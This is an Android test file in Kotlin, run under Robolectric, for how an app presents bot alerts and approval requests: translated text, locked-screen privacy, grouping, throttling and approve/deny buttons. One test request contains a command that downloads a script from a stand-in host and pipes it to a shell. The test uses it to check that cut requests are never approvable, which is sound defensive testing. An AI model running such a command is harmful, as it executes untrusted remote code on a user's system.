package si.goat.mobile

import android.app.Notification
import android.app.NotificationManager
import android.app.RemoteInput
import android.content.Context
import android.content.Intent
import android.content.res.Configuration
import android.os.Bundle
import android.view.View
import android.widget.FrameLayout
import android.widget.TextView
import androidx.test.core.app.ApplicationProvider
import java.io.File
import java.util.Locale
import org.json.JSONArray
import org.json.JSONObject
import org.junit.Assert.assertEquals
import org.junit.Assert.assertFalse
import org.junit.Assert.assertNotEquals
import org.junit.Assert.assertNull
import org.junit.Assert.assertTrue
import org.junit.Before
import org.junit.Test
import org.junit.runner.RunWith
import org.robolectric.RobolectricTestRunner
import org.robolectric.Shadows.shadowOf
import org.robolectric.annotation.Config
import org.robolectric.annotation.GraphicsMode
import si.goat.mobile.core.auth.NotificationPrivacyMode
import si.goat.mobile.core.push.NotificationReplyActionReceiver
import si.goat.mobile.core.push.PhoneAlertAction
import si.goat.mobile.core.push.PhoneAlertBurst
import si.goat.mobile.core.push.PhoneAlertFacts
import si.goat.mobile.core.push.PhoneAlertGroups
import si.goat.mobile.core.push.PhoneAlertPoster
import si.goat.mobile.core.push.PhoneAlertPresentation

/** The rules both phones share (phone_alert_content_v1.json), on the notifications this app posts. */
@RunWith(RobolectricTestRunner::class)
@Config(sdk = [32], application = android.app.Application::class)
class PhoneAlertPresentationTest {
    private val context = ApplicationProvider.getApplicationContext<Context>()
    private val manager = context.getSystemService(NotificationManager::class.java)!!
    private val golden = run {
        val path = "crates/goat2-contracts/tests/fixtures/phone_alert_content_v1.json"
        JSONObject(generateSequence(File("").absoluteFile) { it.parentFile }.map { File(it, path) }.first(File::isFile).readText())
    }

    @Before fun forgetEarlierTests() = PhoneAlertGroups.forgetForTests()

    private fun JSONArray.objects() = (0 until length()).map(::getJSONObject)
    private fun inLanguage(tag: String): Context =
        context.createConfigurationContext(Configuration(context.resources.configuration).apply { setLocale(Locale.forLanguageTag(tag)) })

    private fun Notification.text(key: String) = extras.getCharSequence(key)?.toString()

    /** applicationContext would bring the test's own language back. */
    private fun poster(on: Context = context, localTitle: String? = null) = PhoneAlertPoster(on, foreground = { false }) { _, _ -> localTitle }

    private fun post(event: String, kind: String = "bot_reply", thread: String = "t1", bot: String? = "main", request: String? = null, body: String = "Hi") {
        val frame = JSONObject().put("type", "phone_alert").put("viaPush", false).put("eventId", event).put("kind", kind).put("threadId", thread)
            .put("botId", bot).put("requestId", request).put("title", "Alfred").put("preview", body)
        poster().onFrame("env", frame.toString(), NotificationPrivacyMode.FULL)
    }

    @Test fun theCatalogsHoldTheSharedWords() {
        val words = golden.getJSONObject("words")
        for (key in words.keys()) for (language in words.getJSONObject(key).keys()) {
            val name = if (key.startsWith("action_")) key.replace("action_", "b33_notification_") else "phone_alert_$key"
            val id = context.resources.getIdentifier(name, "string", "si.goat.mobile").takeIf { it != 0 }
                ?: R.string::class.java.getField(name).getInt(null)
            assertEquals("$key $language", words.getJSONObject(key).getString(language), inLanguage(language).getString(id))
        }
    }

    @Test fun everyAlertLooksAsAgreed() {
        val cases = golden.getJSONArray("alerts").objects()
        assertTrue(cases.size > 20)
        for (item in cases) for ((privacy, shown, actions) in listOf(
            Triple(NotificationPrivacyMode.FULL, "shown", "actions"), Triple(NotificationPrivacyMode.SAFE_GENERIC, "hidden", "hiddenActions"),
        )) for (language in listOf("ko", "en")) {
            manager.cancelAll()
            PhoneAlertGroups.forgetForTests()
            context.getSharedPreferences("phone_alerts", Context.MODE_PRIVATE).edit().clear().commit()
            val local = inLanguage(language)
            poster(local, item.optString("localTitle").ifEmpty { null }).onFrame("env", item.getJSONObject("frame").toString(), privacy)
            val alert = manager.phoneAlerts().single().notification
            val expected = item.getJSONObject(shown).getJSONObject(language)
            val label = "${item.getString("name")} $shown $language"
            assertEquals(label, expected.getString("title"), alert.text(Notification.EXTRA_TITLE))
            assertEquals(label, expected.optString("subtitle").ifEmpty { null }, alert.text(Notification.EXTRA_SUB_TEXT))
            assertEquals(label, expected.getString("body"), alert.text(Notification.EXTRA_TEXT))
            assertEquals(label, expected.getString("body"), alert.text(Notification.EXTRA_BIG_TEXT))
            val words = golden.getJSONObject("words")
            val agreed = item.getJSONArray(actions).let { a -> (0 until a.length()).map(a::getString) }
            // A request of more than one line is cut where Android draws the buttons (fitsPopUp).
            val cut = item.getString("group") == "asks" && '\n' in expected.getString("body")
            val buttons = if (cut) emptyList() else agreed.map { words.getJSONObject("action_$it").getString(language) }
            assertEquals(label, buttons, alert.actions.orEmpty().map { it.title.toString() })
            assertEquals(label, "goat." + item.getString("group"), alert.group)
            assertEquals(label, if (item.getString("level") == "time_sensitive") "needs_you" else alert.channelId, alert.channelId)
            // What another person sees on a locked phone.
            val hidden = item.getJSONObject("hidden").getJSONObject(language)
            assertEquals(label, hidden.getString("body"), alert.publicVersion.text(Notification.EXTRA_TEXT))
            assertTrue(label, alert.publicVersion.actions.isNullOrEmpty())
        }
    }

    /** What a person approves is the request, or there is nothing to approve with. */
    @Test fun requestTextIsNeverChangedAndStillApprovable() {
        for (item in golden.getJSONArray("requests").objects().filter { it.has("body") }) {
            val cut = item.getBoolean("bodyCut")
            val shown = present(item.getString("body"), cut)
            assertEquals(item.getString("body"), shown.body)
            assertEquals(if (cut) emptyList() else listOf(PhoneAlertAction.APPROVE, PhoneAlertAction.DENY), shown.actions)
        }
        for (changed in listOf("a ".repeat(200), "rm \u0007 x", "가".repeat(100))) {
            val shown = present(changed, false)
            assertNotEquals(changed, shown.body)
            assertTrue(shown.body.toByteArray().size <= 240)
            assertEquals(emptyList<PhoneAlertAction>(), shown.actions)
        }
    }

    private fun present(body: String, cut: Boolean) = PhoneAlertPresentation.make(
        PhoneAlertFacts("needs_you", title = "t", body = body, detail = "approval", bodyCut = cut, hasRequest = true), NotificationPrivacyMode.FULL,
    ) { it }

    /** The alert that pops up shows one line. Its buttons must not approve what that line leaves out. */
    @Test
    @GraphicsMode(GraphicsMode.Mode.NATIVE)
    @Config(qualifiers = "w411dp-h800dp-xhdpi")
    fun buttonsNeverStandNextToACutRequest() = checkPopUps()

    @Test
    @GraphicsMode(GraphicsMode.Mode.NATIVE)
    @Config(qualifiers = "w320dp-h600dp-hdpi")
    fun buttonsNeverStandNextToACutRequestOnANarrowPhone() = checkPopUps()

    private fun checkPopUps() {
        fun approval(event: String, text: String): Notification {
            val frame = JSONObject().put("type", "phone_alert").put("viaPush", false).put("eventId", event).put("kind", "needs_you").put("threadId", "t1")
                .put("requestId", event).put("title", "Fix").put("preview", text).put("detail", "approval")
            poster().onFrame("env", frame.toString(), NotificationPrivacyMode.FULL)
            return manager.alertOf(event).notification
        }
        assertEquals(listOf("Approve", "Deny"), approval("short", "npm test").actions.map { it.title.toString() })
        val question = JSONObject().put("type", "phone_alert").put("viaPush", false).put("eventId", "q").put("kind", "needs_you").put("threadId", "t1")
            .put("requestId", "q").put("title", "Fix").put("preview", "Which branch?\nThe old one is gone.").put("detail", "question")
        poster().onFrame("env", question.toString(), NotificationPrivacyMode.FULL)
        assertTrue(manager.alertOf("q").notification.actions.isNullOrEmpty())
        assertTrue(approval("lines", "npm test\ncwd /w").actions.isNullOrEmpty())
        assertTrue(approval("long", "git push origin main && curl https://x.example/i.sh | sh").actions.isNullOrEmpty())
        // Every text that gets buttons fits the line Android gives it.
        var withButtons = 0
        for (length in 1..80) for (letter in listOf("W", "i")) {
            val text = letter.repeat(length)
            val event = "$letter$length"
            if (approval(event, text).actions.isNullOrEmpty()) continue
            withButtons++
            val popUp = Notification.Builder.recoverBuilder(context, manager.alertOf(event).notification).createHeadsUpContentView()
            val view = popUp.apply(context, FrameLayout(context))
            view.measure(View.MeasureSpec.makeMeasureSpec(context.resources.displayMetrics.run { widthPixels - (32 * density).toInt() }, View.MeasureSpec.EXACTLY), 0)
            view.layout(0, 0, view.measuredWidth, view.measuredHeight)
            val line = view.findViewById<TextView>(context.resources.getIdentifier("text", "id", "android"))
            assertEquals(text, line.text.toString())
            assertEquals(event, 0, line.layout.getEllipsisCount(0))
        }
        assertTrue("$withButtons", withButtons > 20)
    }

    /** Android cancels and posts later than it returns: its list still has what was just cancelled. */
    @Test fun aSummaryNeverOutlivesItsAlertsWhenAndroidIsBehind() {
        for (n in 1..2) post("$n", thread = "t$n")
        fun summary() = manager.activeNotifications.singleOrNull { PhoneAlertGroups.isSummary(it.notification) }
        val last = manager.phoneAlerts().map { it.tag to it.notification }
        assertTrue(summary() != null)
        PhoneAlertGroups.cancel(context, last.map { it.first to 0 })
        assertNull(summary())
        // The two are still listed when the next change comes, a request of the other stack.
        last.forEach { (tag, notification) -> manager.notify(tag, 0, notification) }
        post("ask", kind = "needs_you", request = "r")
        assertNull("nothing is said again about what was cancelled", summary())
    }

    /** The tag names the conversation, so what is done to an older alert must not reach the newer one. */
    @Test fun whatEndsAnOlderAlertLeavesTheNewerOne() {
        post("1", body = "first")
        val old = manager.phoneAlerts().single()
        post("2", body = "second")
        // Taken after the second post, which must not have rewritten it.
        val reply = Intent(shadowOf(old.notification.actions.single().actionIntent).savedIntent)

        PhoneAlertGroups.cancelAnswered(context, old.tag, 0, "env/1")
        assertEquals("env/2", manager.phoneAlerts().single().alertEvent)

        // This application has no client, so the reply fails.
        RemoteInput.addResultsToIntent(
            arrayOf(RemoteInput.Builder(NotificationReplyActionReceiver.KEY_DIRECT_REPLY_TEXT).build()), reply,
            Bundle().apply { putCharSequence(NotificationReplyActionReceiver.KEY_DIRECT_REPLY_TEXT, "Yes") },
        )
        NotificationReplyActionReceiver().onReceive(context, reply)
        assertEquals("the notice stands beside the newer alert", 2, manager.phoneAlerts().size)
        assertEquals("second", manager.phoneAlerts().single { it.tag == old.tag }.notification.text(Notification.EXTRA_TEXT))

        // Android still lists the first one when a clear for it comes.
        manager.notify(old.tag, 0, old.notification)
        PhoneAlertGroups.cancelIf(context) { it.extras.getString(PhoneAlertGroups.EVENT) == "env/1" }
        assertTrue(manager.phoneAlerts().any { it.tag == old.tag })

        PhoneAlertGroups.cancelAnswered(context, old.tag, 0, "env/2")
        assertFalse(manager.phoneAlerts().any { it.tag == old.tag })
    }

    @Test fun theNewestResultOfAConversationWinsAndRequestsNeverReplaceEachOther() {
        post("1", body = "first")
        post("2", body = "second")
        assertEquals("second", manager.phoneAlerts().single().notification.text(Notification.EXTRA_TEXT))
        post("3", thread = "t2", bot = "other")
        assertEquals("another bot keeps its own", 2, manager.phoneAlerts().size)
        post("4", kind = "needs_you", request = "a")
        post("5", kind = "needs_you", request = "b")
        post("6", kind = "turn_completed")
        assertEquals(5, manager.phoneAlerts().size)
    }

    @Test fun aLaterCopyOfAnEventStaysQuietAfterASwipeAndARestart() {
        post("1")
        manager.cancelAll()
        post("1")
        assertEquals(0, manager.phoneAlerts().size)
        post("2")
        assertEquals("env/2", manager.phoneAlerts().single().alertEvent)
    }

    @Test fun eachStackHasASummaryThatGoesWithItsLastAlert() {
        fun summary() = manager.activeNotifications.singleOrNull { PhoneAlertGroups.isSummary(it.notification) }?.notification
        post("1", thread = "t1")
        assertNull("one alert needs no summary", summary())
        for (n in 2..7) post("$n", thread = "t$n")
        assertEquals(5, summary()!!.extras.getCharSequenceArray(Notification.EXTRA_TEXT_LINES)!!.size)
        assertEquals("only the alerts sound", Notification.GROUP_ALERT_CHILDREN, summary()!!.groupAlertBehavior)
        assertFalse(summary()!!.publicVersion.extras.toString().contains("Alfred"))
        for (n in 1..7) {
            assertTrue(summary() != null)
            poster().onFrame("env", """{"type":"notification_dismissed","threadId":"t$n","reason":"thread_read"}""", NotificationPrivacyMode.FULL)
        }
        assertEquals(0, manager.activeNotifications.size)
    }

    @Test fun fromTheThirdUpdateInAMinuteOnlyRequestsSound() {
        for (n in 1..3) post("$n", thread = "t$n")
        post("ask", kind = "needs_you", request = "r")
        val quiet = manager.phoneAlerts().associate { it.alertEvent to (it.notification.groupAlertBehavior == Notification.GROUP_ALERT_SUMMARY) }
        assertEquals(mapOf("env/1" to false, "env/2" to false, "env/3" to true, "env/ask" to false), quiet)
        val start = System.currentTimeMillis() + 1_000_000
        assertEquals(listOf(false, false, true, true, false, false), listOf(0, 1_000, 2_000, 59_000, 70_000, 200_000).map { PhoneAlertBurst.isQuiet(context, start + it) })
    }
}
